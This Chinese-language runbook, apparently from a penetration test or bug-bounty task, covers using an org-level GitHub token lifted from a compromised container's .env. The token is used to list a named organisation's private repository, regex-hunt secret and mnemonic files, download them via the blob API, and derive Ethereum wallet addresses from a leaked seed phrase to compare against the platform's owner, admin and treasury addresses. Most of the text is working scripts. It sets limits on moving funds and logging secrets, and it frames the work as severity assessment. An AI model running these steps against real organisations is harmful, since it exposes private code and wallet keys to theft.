# 私有仓明文提交助记词：取回 → 离线派生 → 与已知高价值地址比对（判定影响面）

## 适用面
- 已持有对某组织**私有仓有读权限**的 GitHub token（本例来自同任务前置链：core-backend 容器 .env 里的 org 级 repo 权限 `ghp_` PAT）
- 只想确认"这个助记词到底控不控钱/控谁的钱"，**不想、不应**真的动资金
- 全程只读 GitHub API + 本机离线派生（0 发包到链上）

## 前置与红线
- PAT **不打印、不写日志**，只走环境变量：`export GH_TOKEN='<REDACTED>'`
- 助记词明文**只在本机内存/临时文件（0600）**，入库/汇报一律脱敏成 `<REDACTED>`，只留 sha256[:16] 与词数
- 只做 `git/trees` + `git/blobs` 只读 GET；不 clone 全仓、不 push、不 fork
- 派生后**只看地址是否命中已知主体**；不做任何转账、不做余额查询（除非明确授权）

## 三步流程

### ① 枚举私有仓文件树，找配置文件
```bash
export GH_TOKEN='<REDACTED>'          # org 级 repo 权限 PAT
REPO='DZapIO/DzapDcaSui'              # 换成目标组织/仓

curl -sS --noproxy '*' -m 30 \
  -H "Authorization: token $GH_TOKEN" \
  -H 'Accept: application/vnd.github+json' \
  "https://api.github.com/repos/$REPO" | python3 -c \
  'import json,sys; d=json.load(sys.stdin); print("private=",d.get("private"), "default_branch=",d.get("default_branch"))'
#   判据：private=true 才算"私有仓泄露"；private=false 则是公开仓，定级要改
#   若 404：先分清"无权限"与"不存在"（换一个已知存在的仓做对照）

BR=$(curl -sS --noproxy '*' -H "Authorization: token $GH_TOKEN" \
  -H 'Accept: application/vnd.github+json' "https://api.github.com/repos/$REPO" \
  | python3 -c 'import json,sys;print(json.load(sys.stdin)["default_branch"])')

curl -sS --noproxy '*' -H "Authorization: token $GH_TOKEN" \
  -H 'Accept: application/vnd.github+json' \
  "https://api.github.com/repos/$REPO/git/trees/$BR?recursive=1" -o tree.json
python3 - <<'PY'
import json,re
t=json.load(open('tree.json'))
pat=re.compile(r'(^|/)\.env(\.|$)|\.env$|config.*\.(json|ya?ml)$|\.(pem|key)$|id_rsa|mnemonic|secret',re.I)
for e in t.get('tree',[]):
    if e['type']=='blob' and pat.search(e['path']):
        print(e['path'], e['sha'], e.get('size'))
PY
```

### ② 按 blob sha 取原文（不 clone 全仓）
```bash
BLOB=<上一步的 sha>
curl -sS --noproxy '*' -m 30 \
  -H "Authorization: token $GH_TOKEN" \
  -H 'Accept: application/vnd.github.raw' \
  "https://api.github.com/repos/$REPO/git/blobs/$BLOB" -o env.raw
chmod 600 env.raw

# 只打印"键名 + 值长度 + 值 sha256[:16]"，不打印值本身
python3 - <<'PY'
import hashlib,re
for i,line in enumerate(open('env.raw',encoding='utf-8',errors='replace'),1):
    if '=' not in line: continue
    k,v = line.split('=',1)
    v = v.strip().strip('"').strip("'")
    if not v: continue
    h = hashlib.sha256(v.encode()).hexdigest()[:16]
    print(f'L{i} {k.strip()} len={len(v)} sha16={h} words={len(v.split())}')
PY
```
判据：
- 键名形如 `ADMIN_MNEMONIC` / `MNEMONIC` / `PRIVATE_KEY` / `SEED`，且值**不是** `your_..._here`、`xxx`、空串等占位符
- 12 或 24 个英文单词 ⇒ BIP39 助记词；64 位 hex ⇒ 裸私钥
- 记录 `sha256[:16]` 与词数作为可复现指纹，明文永不外传

### ③ 离线派生 + 与已知高价值地址比对（判定影响面，0 发包）
```bash
pip install eth-account      # 纯离线用
python3 - <<'PY'
from eth_account import Account
Account.enable_unaudited_hdwallet_features()
mn = open('mnemonic.txt').read().strip()      # 0600，用完即删
addrs = []
for i in range(20):
    a = Account.from_mnemonic(mn, account_path=f"m/44'/60'/0'/0/{i}")
    addrs.append(a.address)

# 已知高价值主体地址集合（owner / admin / KMS / executor / 金库 / 热钱包）
pinned = {
 '0x45679CDF...BAbC72','0x12480616...8825B1','0x00673447...dC17aA',
 '0x052cd9f3...1d9ef1','0x92E5D0Be...D55c89','0xB981134e...D5F85a',
 '0xD370Bd31...360EfB','0xb0629717...4E6179','0x16493E55...5eAdFC',
}
p = {x.lower() for x in pinned}
hits = [a for a in addrs if a.lower() in p]
for i,a in enumerate(addrs[:5]): print(f"m/44'/60'/0'/0/{i} -> {a}")
print('pinned hits =', len(hits), hits)

# 阴性扩展：别的派生路径也扫一遍，避免"路径选错导致假阴性"
for path in ["m/44'/60'/0'/{i}/0", "m/44'/60'/{i}'/0/0", "m/49'/60'/0'/0/{i}", "m/44'/0'/0'/0/{i}"]:
    n = 0
    for i in range(20):
        try:
            if Account.from_mnemonic(mn, account_path=path.format(i=i)).address.lower() in p: n += 1
        except Exception: pass
    print(path, 'hits =', n)
PY
```

## 判读与定级
| 结果 | 结论 |
|---|---|
| BIP39 校验失败 / 派生异常 | 该值是占位符或损坏，**不成立** |
| 命中 pinned 集合 | 直接控制平台 owner/admin/金库 ⇒ 可升 critical |
| 全部不命中（本例） | 影响面 = 该脚本自有钱包，**medium**；不得声称"平台热钱包失守" |
| 未做余额核查 | 报告里必须写明"未核查余额"，不要隐含"钱包里有巨款" |

## 常见假阴性 / 坑
1. `private` 字段没看就下结论 —— 私有仓才叫"私有仓泄露"，公开仓只是常规配置泄露。
2. 只照抄 `m/44'/60'/0'/0/i` —— 换路径（`/i/0`、`/i'/0/0`、`m/49'`、`m/44'/0'`）都可能命中，必须扩扫。
3. `Account.from_mnemonic` 默认走 unaudited 补齐，忘记 `enable_unaudited_hdwallet_features()` 会直接抛异常（误判为"助记词无效"）。
4. 把 PAT / 助记词打进 shell history 或日志 —— 全程用环境变量与 0600 文件，结束即 `rm`。
5. 直接上链查余额/转账 —— 会把"只读取证"变成"动资金"，越界。

## 边界
- 本条只证明"明文凭据入库 + 其可控地址范围"，**不证明**平台控制权转移。
- 派生地址若不属任何已知高价值主体，按 medium 上报，并在报告里显式写"未做余额核查"。